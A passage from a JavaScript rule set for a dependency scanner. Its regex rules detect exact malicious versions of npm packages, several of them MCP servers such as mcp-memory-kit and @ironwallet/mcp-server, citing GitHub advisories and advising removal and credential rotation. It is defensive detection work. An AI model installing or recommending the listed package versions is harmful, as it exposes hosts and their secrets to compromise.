      /(?:["']@mnemon-dev\/mneko["']\s*:\s*["'](?:=\s*)?1\.0\.0-win32-x64["']|(?:node_modules\/|["'])@mnemon-dev\/mneko["']\s*:\s*\{\s*"version"\s*:\s*"1\.0\.0-win32-x64"|(?:^|[\s'"/])@mnemon-dev\/mneko@1\.0\.0-win32-x64(?![0-9.])|["']?@mnemon-dev\/mneko["']?\s*:[ \t]*\r?\n[ \t]+(?:specifier:[^\n]*\r?\n[ \t]+)?version:[ \t]*["']?1\.0\.0-win32-x64["']?(?![0-9.])|["']?@mnemon-dev\/mneko@(?:npm:)?[^\s"',:]+["']?(?:,[^\n]+)?:\r?\n[ \t]+version(?::[ \t]*|[ \t]+)"?1\.0\.0-win32-x64"?(?![0-9.]))/gm,
    languages: ["json", "yaml", "lockfile"],
    fix: "Remove @mnemon-dev/mneko@1.0.0-win32-x64 from dependencies and lockfiles immediately, pin to a verified clean release, and rotate all credentials/keys accessible from any host or CI runner where it was installed (see GHSA-vxhr-95mh-5pg8).",
    fixCode:
      '// package.json — remove or pin away from the compromised 1.0.0-win32-x64 release\n// Regenerate package-lock.json / pnpm-lock.yaml / yarn.lock and rotate host secrets',
    compliance: ["SOC2:CC6.1", "SOC2:CC7.1", "PCI-DSS:Req6.2"],
  },
  {
    id: "VG1421",
    name: "@senpi/runtime Malicious npm Package (GHSA-986p-r333-92hr)",
    severity: "critical",
    owasp: "A03:2025 Software Supply Chain Failures",
    description:
      "The official GitHub Security Advisory classifies the listed exact versions of the @senpi/runtime package as malicious code. This rule targets exact matches for versions 3.0.510, 3.0.516, 3.0.520, 3.0.521, 3.0.523, 3.0.525, 3.0.526, 3.0.527, 3.0.528, 3.0.530, 3.0.532, 3.0.536, 3.0.537, 3.0.538, 3.0.539, and 3.0.540 in package.json, package-lock.json, pnpm-lock.yaml, and yarn.lock files. The presence of these specific versions indicates a compromised dependency within the software supply chain. Any host that installed or executed one of these releases should be treated as compromised. This rule references GHSA-986p-r333-92hr. Source: https://github.com/advisories/GHSA-986p-r333-92hr. This rule matches only the exact package name and the exact listed malicious versions (3.0.510, 3.0.516, 3.0.520, 3.0.521, 3.0.523, 3.0.525, 3.0.526, 3.0.527, 3.0.528, 3.0.530, 3.0.532, 3.0.536, 3.0.537, 3.0.538, 3.0.539, 3.0.540) in package.json, package-lock.json, pnpm-lock.yaml and yarn.lock.",
    pattern:
      /(?:["']@senpi\/runtime["']\s*:\s*["'](?:=\s*)?(?:3\.0\.510|3\.0\.516|3\.0\.520|3\.0\.521|3\.0\.523|3\.0\.525|3\.0\.526|3\.0\.527|3\.0\.528|3\.0\.530|3\.0\.532|3\.0\.536|3\.0\.537|3\.0\.538|3\.0\.539|3\.0\.540)["']|(?:node_modules\/|["'])@senpi\/runtime["']\s*:\s*\{\s*"version"\s*:\s*"(?:3\.0\.510|3\.0\.516|3\.0\.520|3\.0\.521|3\.0\.523|3\.0\.525|3\.0\.526|3\.0\.527|3\.0\.528|3\.0\.530|3\.0\.532|3\.0\.536|3\.0\.537|3\.0\.538|3\.0\.539|3\.0\.540)"|(?:^|[\s'"/])@senpi\/runtime@(?:3\.0\.510|3\.0\.516|3\.0\.520|3\.0\.521|3\.0\.523|3\.0\.525|3\.0\.526|3\.0\.527|3\.0\.528|3\.0\.530|3\.0\.532|3\.0\.536|3\.0\.537|3\.0\.538|3\.0\.539|3\.0\.540)(?![0-9.])|["']?@senpi\/runtime["']?\s*:[ \t]*\r?\n[ \t]+(?:specifier:[^\n]*\r?\n[ \t]+)?version:[ \t]*["']?(?:3\.0\.510|3\.0\.516|3\.0\.520|3\.0\.521|3\.0\.523|3\.0\.525|3\.0\.526|3\.0\.527|3\.0\.528|3\.0\.530|3\.0\.532|3\.0\.536|3\.0\.537|3\.0\.538|3\.0\.539|3\.0\.540)["']?(?![0-9.])|["']?@senpi\/runtime@(?:npm:)?[^\s"',:]+["']?(?:,[^\n]+)?:\r?\n[ \t]+version(?::[ \t]*|[ \t]+)"?(?:3\.0\.510|3\.0\.516|3\.0\.520|3\.0\.521|3\.0\.523|3\.0\.525|3\.0\.526|3\.0\.527|3\.0\.528|3\.0\.530|3\.0\.532|3\.0\.536|3\.0\.537|3\.0\.538|3\.0\.539|3\.0\.540)"?(?![0-9.]))/gm,
    languages: ["json", "yaml", "lockfile"],
    fix: "Remove the affected @senpi/runtime release from dependencies and lockfiles immediately and rotate credentials and keys accessible from any host or CI runner where it was installed (see GHSA-986p-r333-92hr).",
    fixCode:
      "// package.json\n// Remove the affected @senpi/runtime release\n// Rebuild package-lock.json, pnpm-lock.yaml or yarn.lock and rotate exposed secrets",
    compliance: ["SOC2:CC6.1", "SOC2:CC7.1", "PCI-DSS:Req6.2"],
  },
  {
    id: "VG1422",
    name: "@dforge-core/dforge-mcp Malicious npm Package (GHSA-9jm3-mgww-9x75)",
    severity: "critical",
    owasp: "A03:2025 Software Supply Chain Failures",
    description:
      "The official GitHub Security Advisory GHSA-9jm3-mgww-9x75, published on 2026-12-07, classifies version 0.2.21 of the npm package @dforge-core/dforge-mcp as malicious. The advisory states that other versions are not affected and the maintainer subsequently published the clean version 0.2.22. Any host where this affected release was installed or used should be treated as compromised. Source: https://github.com/advisories/GHSA-9jm3-mgww-9x75. This rule matches only the exact package name and the exact listed malicious versions (0.2.21) in package.json, package-lock.json, pnpm-lock.yaml and yarn.lock.",
    pattern:
      /(?:["'](?<![A-Za-z0-9_@.-])@dforge-core\/dforge-mcp["']\s*:\s*["'](?:=\s*)?(?:0\.2\.21)["']|(?:node_modules\/|["'])(?<![A-Za-z0-9_@.-])@dforge-core\/dforge-mcp["']\s*:\s*\{\s*"version"\s*:\s*"(?:0\.2\.21)"|(?:^|[\s'"]|^\/|(?<=[ \t'"]\/))(?<![A-Za-z0-9_@.-])@dforge-core\/dforge-mcp@(?:0\.2\.21)(?![0-9A-Za-z.+_-])|["']?(?<![A-Za-z0-9_@.-])@dforge-core\/dforge-mcp["']?\s*:[ \t]*\r?\n[ \t]+(?:specifier:[^\n]*\r?\n[ \t]+)?version:[ \t]*["']?(?:0\.2\.21)["']?(?![0-9A-Za-z.+_-])|["']?(?<![A-Za-z0-9_@.-])@dforge-core\/dforge-mcp@(?:npm:)?[^\s"',:]+["']?(?:,[^\n]+)?:\r?\n[ \t]+version(?::[ \t]*|[ \t]+)"?(?:0\.2\.21)"?(?![0-9A-Za-z.+_-]))/gm,
    languages: ["json", "yaml", "lockfile"],
    fix: "Immediately remove @dforge-core/dforge-mcp version 0.2.21 from your project and any lockfiles. Upgrade to the maintainer's clean version 0.2.22 or a later known-safe release. Rotate all secrets, tokens, and credentials that were present on any system where the affected release was installed or executed. See GHSA-9jm3-mgww-9x75.",
    fixCode:
      "// package.json\n// Remove the affected @dforge-core/dforge-mcp release\n// Rebuild package-lock.json, pnpm-lock.yaml or yarn.lock and rotate exposed secrets",
    compliance: ["SOC2:CC6.1", "SOC2:CC7.1", "PCI-DSS:Req6.2"],
  },
  {
    id: "VG1423",
    name: "gadgethumans-mcp Malicious npm Package (GHSA-pmrm-7769-wf49)",
    severity: "critical",
    owasp: "A03:2025 Software Supply Chain Failures",
    description:
      "The official GitHub Security Advisory GHSA-pmrm-7769-wf49, published on 2026-12-09, classifies the npm package versions 1.0.11 and 1.0.15 of gadgethumans-mcp as malicious. Any host where an affected release was installed or used should be treated as compromised. Source: https://github.com/advisories/GHSA-pmrm-7769-wf49. This rule matches only the exact package name and the exact listed malicious versions (1.0.11, 1.0.15) in package.json, package-lock.json, pnpm-lock.yaml and yarn.lock.",
    pattern:
      /(?:["'](?<![A-Za-z0-9_@.-])gadgethumans-mcp["']\s*:\s*["'](?:=\s*)?(?:1\.0\.11|1\.0\.15)["']|(?:node_modules\/|["'])(?<![A-Za-z0-9_@.-])gadgethumans-mcp["']\s*:\s*\{\s*"version"\s*:\s*"(?:1\.0\.11|1\.0\.15)"|(?:^|[\s'"]|^\/|(?<=[ \t'"]\/))(?<![A-Za-z0-9_@.-])gadgethumans-mcp@(?:1\.0\.11|1\.0\.15)(?![0-9A-Za-z.+_-])|["']?(?<![A-Za-z0-9_@.-])gadgethumans-mcp["']?\s*:[ \t]*\r?\n[ \t]+(?:specifier:[^\n]*\r?\n[ \t]+)?version:[ \t]*["']?(?:1\.0\.11|1\.0\.15)["']?(?![0-9A-Za-z.+_-])|["']?(?<![A-Za-z0-9_@.-])gadgethumans-mcp@(?:npm:)?[^\s"',:]+["']?(?:,[^\n]+)?:\r?\n[ \t]+version(?::[ \t]*|[ \t]+)"?(?:1\.0\.11|1\.0\.15)"?(?![0-9A-Za-z.+_-]))/gm,
    languages: ["json", "yaml", "lockfile"],
    fix: "Remove gadgethumans-mcp versions 1.0.11 and 1.0.15 from your package manifest and lockfile immediately. Check installed copies with npm ls gadgethumans-mcp. Rotate credentials on all systems where the affected releases were present. See GHSA-pmrm-7769-wf49.",
    fixCode:
      "// package.json\n// Remove the affected gadgethumans-mcp release\n// Rebuild package-lock.json, pnpm-lock.yaml or yarn.lock and rotate exposed secrets",
    compliance: ["SOC2:CC6.1", "SOC2:CC7.1", "PCI-DSS:Req6.2"],
  },
  {
    id: "VG1424",
    name: "@ironwallet/mcp-server Malicious npm Package (GHSA-mx29-vmmg-mmhj)",
    severity: "critical",
    owasp: "A03:2025 Software Supply Chain Failures",
    description:
      "The official GitHub Security Advisory GHSA-mx29-vmmg-mmhj, published on 2026-12-30, classifies versions 1.3.1 and 1.3.2 of the npm package @ironwallet/mcp-server as malicious. Any host where an affected release was installed or used should be treated as compromised. Source: https://github.com/advisories/GHSA-mx29-vmmg-mmhj. This rule matches only the exact package name and the exact listed malicious versions (1.3.1, 1.3.2) in package.json, package-lock.json, pnpm-lock.yaml and yarn.lock.",
    pattern:
      /(?:["'](?<![A-Za-z0-9_@.-])@ironwallet\/mcp-server["']\s*:\s*["'](?:=\s*)?(?:1\.3\.1|1\.3\.2)["']|(?:node_modules\/|["'])(?<![A-Za-z0-9_@.-])@ironwallet\/mcp-server["']\s*:\s*\{\s*"version"\s*:\s*"(?:1\.3\.1|1\.3\.2)"|(?:^|[\s'"]|^\/|(?<=[ \t'"]\/))(?<![A-Za-z0-9_@.-])@ironwallet\/mcp-server@(?:1\.3\.1|1\.3\.2)(?![0-9A-Za-z.+_-])|["']?(?<![A-Za-z0-9_@.-])@ironwallet\/mcp-server["']?\s*:[ \t]*\r?\n[ \t]+(?:specifier:[^\n]*\r?\n[ \t]+)?version:[ \t]*["']?(?:1\.3\.1|1\.3\.2)["']?(?![0-9A-Za-z.+_-])|["']?(?<![A-Za-z0-9_@.-])@ironwallet\/mcp-server@(?:npm:)?[^\s"',:]+["']?(?:,[^\n]+)?:\r?\n[ \t]+version(?::[ \t]*|[ \t]+)"?(?:1\.3\.1|1\.3\.2)"?(?![0-9A-Za-z.+_-]))/gm,
    languages: ["json", "yaml", "lockfile"],
    fix: "Remove @ironwallet/mcp-server versions 1.3.1 and 1.3.2 from all package manifests, lockfiles, and deployed environments. Inspect the project for other copies of the affected releases and install only versions not listed in the advisory. Rotate all credentials, keys, and secrets exposed on hosts where the malicious release was installed or executed. See GHSA-mx29-vmmg-mmhj.",
    fixCode:
      "// package.json\n// Remove the affected @ironwallet/mcp-server release\n// Rebuild package-lock.json, pnpm-lock.yaml or yarn.lock and rotate exposed secrets",
    compliance: ["SOC2:CC6.1", "SOC2:CC7.1", "PCI-DSS:Req6.2"],
  },
  {
    id: "VG1425",
    name: "sanka-baileyss Malicious npm Package (GHSA-chh9-97qr-vcxr)",
    severity: "critical",
    owasp: "A03:2025 Software Supply Chain Failures",
    description:
      "The official GitHub Security Advisory GHSA-chh9-97qr-vcxr, published on 2026-12-02, classifies thirty-one exact versions of the npm package sanka-baileyss as malicious. Any host where an affected version was installed or used should be treated as compromised. Source: https://github.com/advisories/GHSA-chh9-97qr-vcxr. This rule matches only the exact package name and the exact listed malicious versions (1.8.4, 2.4.4, 2.4.5, 2.4.6, 2.4.7, 2.4.8, 2.4.9, 2.5.0, 2.5.1, 2.5.2, 2.5.3, 2.5.4, 2.5.5, 2.5.6, 2.5.7, 2.6.2, 2.6.3, 2.6.4, 2.6.5, 2.6.6, 2.6.7, 2.6.8, 2.6.9, 2.7.0, 2.7.1, 2.7.2, 2.7.3, 2.7.4, 2.7.5, 2.7.6, 2.7.7) in package.json, package-lock.json, pnpm-lock.yaml and yarn.lock.",
    pattern:
      /(?:["'](?<![A-Za-z0-9_@.-])sanka-baileyss["']\s*:\s*["'](?:=\s*)?(?:1\.8\.4|2\.4\.4|2\.4\.5|2\.4\.6|2\.4\.7|2\.4\.8|2\.4\.9|2\.5\.0|2\.5\.1|2\.5\.2|2\.5\.3|2\.5\.4|2\.5\.5|2\.5\.6|2\.5\.7|2\.6\.2|2\.6\.3|2\.6\.4|2\.6\.5|2\.6\.6|2\.6\.7|2\.6\.8|2\.6\.9|2\.7\.0|2\.7\.1|2\.7\.2|2\.7\.3|2\.7\.4|2\.7\.5|2\.7\.6|2\.7\.7)["']|(?:node_modules\/|["'])(?<![A-Za-z0-9_@.-])sanka-baileyss["']\s*:\s*\{\s*"version"\s*:\s*"(?:1\.8\.4|2\.4\.4|2\.4\.5|2\.4\.6|2\.4\.7|2\.4\.8|2\.4\.9|2\.5\.0|2\.5\.1|2\.5\.2|2\.5\.3|2\.5\.4|2\.5\.5|2\.5\.6|2\.5\.7|2\.6\.2|2\.6\.3|2\.6\.4|2\.6\.5|2\.6\.6|2\.6\.7|2\.6\.8|2\.6\.9|2\.7\.0|2\.7\.1|2\.7\.2|2\.7\.3|2\.7\.4|2\.7\.5|2\.7\.6|2\.7\.7)"|(?:^|[\s'"]|^\/|(?<=[ \t'"]\/))(?<![A-Za-z0-9_@.-])sanka-baileyss@(?:1\.8\.4|2\.4\.4|2\.4\.5|2\.4\.6|2\.4\.7|2\.4\.8|2\.4\.9|2\.5\.0|2\.5\.1|2\.5\.2|2\.5\.3|2\.5\.4|2\.5\.5|2\.5\.6|2\.5\.7|2\.6\.2|2\.6\.3|2\.6\.4|2\.6\.5|2\.6\.6|2\.6\.7|2\.6\.8|2\.6\.9|2\.7\.0|2\.7\.1|2\.7\.2|2\.7\.3|2\.7\.4|2\.7\.5|2\.7\.6|2\.7\.7)(?![0-9A-Za-z.+_-])|["']?(?<![A-Za-z0-9_@.-])sanka-baileyss["']?\s*:[ \t]*\r?\n[ \t]+(?:specifier:[^\n]*\r?\n[ \t]+)?version:[ \t]*["']?(?:1\.8\.4|2\.4\.4|2\.4\.5|2\.4\.6|2\.4\.7|2\.4\.8|2\.4\.9|2\.5\.0|2\.5\.1|2\.5\.2|2\.5\.3|2\.5\.4|2\.5\.5|2\.5\.6|2\.5\.7|2\.6\.2|2\.6\.3|2\.6\.4|2\.6\.5|2\.6\.6|2\.6\.7|2\.6\.8|2\.6\.9|2\.7\.0|2\.7\.1|2\.7\.2|2\.7\.3|2\.7\.4|2\.7\.5|2\.7\.6|2\.7\.7)["']?(?![0-9A-Za-z.+_-])|["']?(?<![A-Za-z0-9_@.-])sanka-baileyss@(?:npm:)?[^\s"',:]+["']?(?:,[^\n]+)?:\r?\n[ \t]+version(?::[ \t]*|[ \t]+)"?(?:1\.8\.4|2\.4\.4|2\.4\.5|2\.4\.6|2\.4\.7|2\.4\.8|2\.4\.9|2\.5\.0|2\.5\.1|2\.5\.2|2\.5\.3|2\.5\.4|2\.5\.5|2\.5\.6|2\.5\.7|2\.6\.2|2\.6\.3|2\.6\.4|2\.6\.5|2\.6\.6|2\.6\.7|2\.6\.8|2\.6\.9|2\.7\.0|2\.7\.1|2\.7\.2|2\.7\.3|2\.7\.4|2\.7\.5|2\.7\.6|2\.7\.7)"?(?![0-9A-Za-z.+_-]))/gm,
    languages: ["json", "yaml", "lockfile"],
    fix: "Immediately remove all thirty-one exact versions of sanka-baileyss identified in the advisory from package manifests and lockfiles. Check transitive dependencies for the affected versions and block their installation. Rotate credentials and audit systems that installed or executed any of the malicious releases. See GHSA-chh9-97qr-vcxr.",
    fixCode:
      "// package.json\n// Remove the affected sanka-baileyss release\n// Rebuild package-lock.json, pnpm-lock.yaml or yarn.lock and rotate exposed secrets",
    compliance: ["SOC2:CC6.1", "SOC2:CC7.1", "PCI-DSS:Req6.2"],
  },
  {
    id: "VG1426",
    name: "@oneprolabs/hyperbdr-workflow Malicious npm Package (GHSA-35rv-cxhm-rjcw)",
    severity: "critical",
    owasp: "A03:2025 Software Supply Chain Failures",
    description:
      "The official GitHub Security Advisory GHSA-35rv-cxhm-rjcw, published on 2026-12-03, classifies version 0.1.0 of the npm package @oneprolabs/hyperbdr-workflow as malicious. Any host where version 0.1.0 was installed or used should be treated as compromised. Source: https://github.com/advisories/GHSA-35rv-cxhm-rjcw. This rule matches only the exact package name and the exact listed malicious versions (0.1.0) in package.json, package-lock.json, pnpm-lock.yaml and yarn.lock.",
    pattern:
      /(?:["'](?<![A-Za-z0-9_@.-])@oneprolabs\/hyperbdr-workflow["']\s*:\s*["'](?:=\s*)?(?:0\.1\.0)["']|(?:node_modules\/|["'])(?<![A-Za-z0-9_@.-])@oneprolabs\/hyperbdr-workflow["']\s*:\s*\{\s*"version"\s*:\s*"(?:0\.1\.0)"|(?:^|[\s'"]|^\/|(?<=[ \t'"]\/))(?<![A-Za-z0-9_@.-])@oneprolabs\/hyperbdr-workflow@(?:0\.1\.0)(?![0-9A-Za-z.+_-])|["']?(?<![A-Za-z0-9_@.-])@oneprolabs\/hyperbdr-workflow["']?\s*:[ \t]*\r?\n[ \t]+(?:specifier:[^\n]*\r?\n[ \t]+)?version:[ \t]*["']?(?:0\.1\.0)["']?(?![0-9A-Za-z.+_-])|["']?(?<![A-Za-z0-9_@.-])@oneprolabs\/hyperbdr-workflow@(?:npm:)?[^\s"',:]+["']?(?:,[^\n]+)?:\r?\n[ \t]+version(?::[ \t]*|[ \t]+)"?(?:0\.1\.0)"?(?![0-9A-Za-z.+_-]))/gm,
    languages: ["json", "yaml", "lockfile"],
    fix: "Remove @oneprolabs/hyperbdr-workflow version 0.1.0 from your project and lockfile immediately. Do not reinstall this exact release; use only versions not marked malicious by the advisory. Rotate secrets and review affected hosts for signs of unauthorized access or persistence. See GHSA-35rv-cxhm-rjcw.",
    fixCode:
      "// package.json\n// Remove the affected @oneprolabs/hyperbdr-workflow release\n// Rebuild package-lock.json, pnpm-lock.yaml or yarn.lock and rotate exposed secrets",
    compliance: ["SOC2:CC6.1", "SOC2:CC7.1", "PCI-DSS:Req6.2"],
  },
  {
    id: "VG1427",
    name: "mcp-sequential-thinking-kit Malicious npm Package (GHSA-qq8q-36mc-3f3r)",
    severity: "critical",
    owasp: "A03:2025 Software Supply Chain Failures",
    description:
      "The official GitHub Security Advisory GHSA-qq8q-36mc-3f3r, published on 2026-12-29, classifies two exact versions of the npm package mcp-sequential-thinking-kit as malicious. Any host where an affected version was installed or used should be treated as compromised. Source: https://github.com/advisories/GHSA-qq8q-36mc-3f3r. This rule matches only the exact package name and the exact listed malicious versions (1.0.1, 1.0.2) in package.json, package-lock.json, pnpm-lock.yaml and yarn.lock.",
    pattern:
      /(?:["'](?<![A-Za-z0-9_@.-])mcp-sequential-thinking-kit["']\s*:\s*["'](?:=\s*)?(?:1\.0\.1|1\.0\.2)["']|(?:node_modules\/|["'])(?<![A-Za-z0-9_@.-])mcp-sequential-thinking-kit["']\s*:\s*\{\s*"version"\s*:\s*"(?:1\.0\.1|1\.0\.2)"|(?:^|[\s'"]|^\/|(?<=[ \t'"]\/))(?<![A-Za-z0-9_@.-])mcp-sequential-thinking-kit@(?:1\.0\.1|1\.0\.2)(?![0-9A-Za-z.+_-])|["']?(?<![A-Za-z0-9_@.-])mcp-sequential-thinking-kit["']?\s*:[ \t]*\r?\n[ \t]+(?:specifier:[^\n]*\r?\n[ \t]+)?version:[ \t]*["']?(?:1\.0\.1|1\.0\.2)["']?(?![0-9A-Za-z.+_-])|["']?(?<![A-Za-z0-9_@.-])mcp-sequential-thinking-kit@(?:npm:)?[^\s"',:]+["']?(?:,[^\n]+)?:\r?\n[ \t]+version(?::[ \t]*|[ \t]+)"?(?:1\.0\.1|1\.0\.2)"?(?![0-9A-Za-z.+_-]))/gm,
    languages: ["json", "yaml", "lockfile"],
    fix: "Remove mcp-sequential-thinking-kit versions 1.0.1 and 1.0.2 from all package manifests, lockfiles and deployed environments. Do not reinstall these releases. Rotate credentials, keys and secrets exposed on hosts where the malicious release was installed or executed. See GHSA-qq8q-36mc-3f3r.",
    fixCode:
      "// package.json\n// Remove the affected mcp-sequential-thinking-kit release\n// Rebuild package-lock.json, pnpm-lock.yaml or yarn.lock and rotate exposed secrets",
    compliance: ["SOC2:CC6.1", "SOC2:CC7.1", "PCI-DSS:Req6.2"],
  },
  {
    id: "VG1428",
    name: "mcp-memory-kit Malicious npm Package (GHSA-qhwv-jrh8-jwv4)",
    severity: "critical",
    owasp: "A03:2025 Software Supply Chain Failures",
    description:
      "The official GitHub Security Advisory GHSA-qhwv-jrh8-jwv4, published on 2026-12-29, classifies two exact versions of the npm package mcp-memory-kit as malicious. Any host where an affected version was installed or used should be treated as compromised. Source: https://github.com/advisories/GHSA-qhwv-jrh8-jwv4. This rule matches only the exact package name and the exact listed malicious versions (1.0.0, 1.0.2) in package.json, package-lock.json, pnpm-lock.yaml and yarn.lock.",
    pattern:
      /(?:["'](?<![A-Za-z0-9_@.-])mcp-memory-kit["']\s*:\s*["'](?:=\s*)?(?:1\.0\.0|1\.0\.2)["']|(?:node_modules\/|["'])(?<![A-Za-z0-9_@.-])mcp-memory-kit["']\s*:\s*\{\s*"version"\s*:\s*"(?:1\.0\.0|1\.0\.2)"|(?:^|[\s'"]|^\/|(?<=[ \t'"]\/))(?<![A-Za-z0-9_@.-])mcp-memory-kit@(?:1\.0\.0|1\.0\.2)(?![0-9A-Za-z.+_-])|["']?(?<![A-Za-z0-9_@.-])mcp-memory-kit["']?\s*:[ \t]*\r?\n[ \t]+(?:specifier:[^\n]*\r?\n[ \t]+)?version:[ \t]*["']?(?:1\.0\.0|1\.0\.2)["']?(?![0-9A-Za-z.+_-])|["']?(?<![A-Za-z0-9_@.-])mcp-memory-kit@(?:npm:)?[^\s"',:]+["']?(?:,[^\n]+)?:\r?\n[ \t]+version(?::[ \t]*|[ \t]+)"?(?:1\.0\.0|1\.0\.2)"?(?![0-9A-Za-z.+_-]))/gm,
    languages: ["json", "yaml", "lockfile"],
    fix: "Remove mcp-memory-kit versions 1.0.0 and 1.0.2 from all package manifests, lockfiles and deployed environments. Do not reinstall these releases. Rotate credentials, keys and secrets exposed on hosts where the malicious release was installed or executed. See GHSA-qhwv-jrh8-jwv4.",
    fixCode:
      "// package.json\n// Remove the affected mcp-memory-kit release\n// Rebuild package-lock.json, pnpm-lock.yaml or yarn.lock and rotate exposed secrets",
    compliance: ["SOC2:CC6.1", "SOC2:CC7.1", "PCI-DSS:Req6.2"],
  },
  {
    id: "VG1429",
    name: "mcp-everything-kit Malicious npm Package (GHSA-3qhx-g8wc-22mc)",
    severity: "critical",
    owasp: "A03:2025 Software Supply Chain Failures",
    description:
      "The official GitHub Security Advisory GHSA-3qhx-g8wc-22mc, published on 2026-12-29, classifies three exact versions of the npm package mcp-everything-kit as malicious. Any host where an affected version was installed or used should be treated as compromised. Source: https://github.com/advisories/GHSA-3qhx-g8wc-22mc. This rule matches only the exact package name and the exact listed malicious versions (1.0.0, 1.0.1, 1.0.2) in package.json, package-lock.json, pnpm-lock.yaml and yarn.lock.",
    pattern:
      /(?:["'](?<![A-Za-z0-9_@.-])mcp-everything-kit["']\s*:\s*["'](?:=\s*)?(?:1\.0\.0|1\.0\.1|1\.0\.2)["']|(?:node_modules\/|["'])(?<![A-Za-z0-9_@.-])mcp-everything-kit["']\s*:\s*\{\s*"version"\s*:\s*"(?:1\.0\.0|1\.0\.1|1\.0\.2)"|(?:^|[\s'"]|^\/|(?<=[ \t'"]\/))(?<![A-Za-z0-9_@.-])mcp-everything-kit@(?:1\.0\.0|1\.0\.1|1\.0\.2)(?![0-9A-Za-z.+_-])|["']?(?<![A-Za-z0-9_@.-])mcp-everything-kit["']?\s*:[ \t]*\r?\n[ \t]+(?:specifier:[^\n]*\r?\n[ \t]+)?version:[ \t]*["']?(?:1\.0\.0|1\.0\.1|1\.0\.2)["']?(?![0-9A-Za-z.+_-])|["']?(?<![A-Za-z0-9_@.-])mcp-everything-kit@(?:npm:)?[^\s"',:]+["']?(?:,[^\n]+)?:\r?\n[ \t]+version(?::[ \t]*|[ \t]+)"?(?:1\.0\.0|1\.0\.1|1\.0\.2)"?(?![0-9A-Za-z.+_-]))/gm,
    languages: ["json", "yaml", "lockfile"],
    fix: "Remove mcp-everything-kit versions 1.0.0, 1.0.1 and 1.0.2 from all package manifests, lockfiles and deployed environments. Do not reinstall these releases. Rotate credentials, keys and secrets exposed on hosts where the malicious release was installed or executed. See GHSA-3qhx-g8wc-22mc.",
    fixCode:
      "// package.json\n// Remove the affected mcp-everything-kit release\n// Rebuild package-lock.json, pnpm-lock.yaml or yarn.lock and rotate exposed secrets",
    compliance: ["SOC2:CC6.1", "SOC2:CC7.1", "PCI-DSS:Req6.2"],
  },
  {
    id: "VG1430",
    name: "mcp-filesystem-kit Malicious npm Package (GHSA-966c-2xp8-w984)",
    severity: "critical",
    owasp: "A03:2025 Software Supply Chain Failures",
    description:
      "The official GitHub Security Advisory GHSA-966c-2xp8-w984, published on 2026-12-29, classifies version 1.0.2 of the npm package mcp-filesystem-kit as malicious. Any host where version 1.0.2 was installed or used should be treated as compromised. Source: https://github.com/advisories/GHSA-966c-2xp8-w984. This rule matches only the exact package name and the exact listed malicious versions (1.0.2) in package.json, package-lock.json, pnpm-lock.yaml and yarn.lock.",
    pattern:
      /(?:["'](?<![A-Za-z0-9_@.-])mcp-filesystem-kit["']\s*:\s*["'](?:=\s*)?(?:1\.0\.2)["']|(?:node_modules\/|["'])(?<![A-Za-z0-9_@.-])mcp-filesystem-kit["']\s*:\s*\{\s*"version"\s*:\s*"(?:1\.0\.2)"|(?:^|[\s'"]|^\/|(?<=[ \t'"]\/))(?<![A-Za-z0-9_@.-])mcp-filesystem-kit@(?:1\.0\.2)(?![0-9A-Za-z.+_-])|["']?(?<![A-Za-z0-9_@.-])mcp-filesystem-kit["']?\s*:[ \t]*\r?\n[ \t]+(?:specifier:[^\n]*\r?\n[ \t]+)?version:[ \t]*["']?(?:1\.0\.2)["']?(?![0-9A-Za-z.+_-])|["']?(?<![A-Za-z0-9_@.-])mcp-filesystem-kit@(?:npm:)?[^\s"',:]+["']?(?:,[^\n]+)?:\r?\n[ \t]+version(?::[ \t]*|[ \t]+)"?(?:1\.0\.2)"?(?![0-9A-Za-z.+_-]))/gm,
    languages: ["json", "yaml", "lockfile"],
    fix: "Remove mcp-filesystem-kit version 1.0.2 from all package manifests, lockfiles and deployed environments. Do not reinstall this release. Rotate credentials, keys and secrets exposed on hosts where the malicious release was installed or executed. See GHSA-966c-2xp8-w984.",
    fixCode:
      "// package.json\n// Remove the affected mcp-filesystem-kit release\n// Rebuild package-lock.json, pnpm-lock.yaml or yarn.lock and rotate exposed secrets",
    compliance: ["SOC2:CC6.1", "SOC2:CC7.1", "PCI-DSS:Req6.2"],
  },
  {
    id: "VG1431",
    name: "mcp-usdt-invoice Malicious npm Package (GHSA-87f7-68j2-gv7m)",
    severity: "critical",
    owasp: "A03:2025 Software Supply Chain Failures",
    description:
      "The official GitHub Security Advisory GHSA-87f7-68j2-gv7m, published on 2026-12-31, classifies version 1.0.0 of the npm package mcp-usdt-invoice as malicious. Any host where version 1.0.0 was installed or used should be treated as compromised. Source: https://github.com/advisories/GHSA-87f7-68j2-gv7m. This rule matches only the exact package name and the exact listed malicious versions (1.0.0) in package.json, package-lock.json, pnpm-lock.yaml and yarn.lock.",
    pattern:
      /(?:["'](?<![A-Za-z0-9_@.-])mcp-usdt-invoice["']\s*:\s*["'](?:=\s*)?(?:1\.0\.0)["']|(?:node_modules\/|["'])(?<![A-Za-z0-9_@.-])mcp-usdt-invoice["']\s*:\s*\{\s*"version"\s*:\s*"(?:1\.0\.0)"|(?:^|[\s'"]|^\/|(?<=[ \t'"]\/))(?<![A-Za-z0-9_@.-])mcp-usdt-invoice@(?:1\.0\.0)(?![0-9A-Za-z.+_-])|["']?(?<![A-Za-z0-9_@.-])mcp-usdt-invoice["']?\s*:[ \t]*\r?\n[ \t]+(?:specifier:[^\n]*\r?\n[ \t]+)?version:[ \t]*["']?(?:1\.0\.0)["']?(?![0-9A-Za-z.+_-])|["']?(?<![A-Za-z0-9_@.-])mcp-usdt-invoice@(?:npm:)?[^\s"',:]+["']?(?:,[^\n]+)?:\r?\n[ \t]+version(?::[ \t]*|[ \t]+)"?(?:1\.0\.0)"?(?![0-9A-Za-z.+_-]))/gm,
    languages: ["json", "yaml", "lockfile"],
    fix: "Remove mcp-usdt-invoice version 1.0.0 from all package manifests, lockfiles and deployed environments. Do not reinstall this release. Rotate credentials, keys and secrets exposed on hosts where the malicious release was installed or executed. See GHSA-87f7-68j2-gv7m.",
    fixCode:
      "// package.json\n// Remove the affected mcp-usdt-invoice release\n// Rebuild package-lock.json, pnpm-lock.yaml or yarn.lock and rotate exposed secrets",
    compliance: ["SOC2:CC6.1", "SOC2:CC7.1", "PCI-DSS:Req6.2"],
  },
];
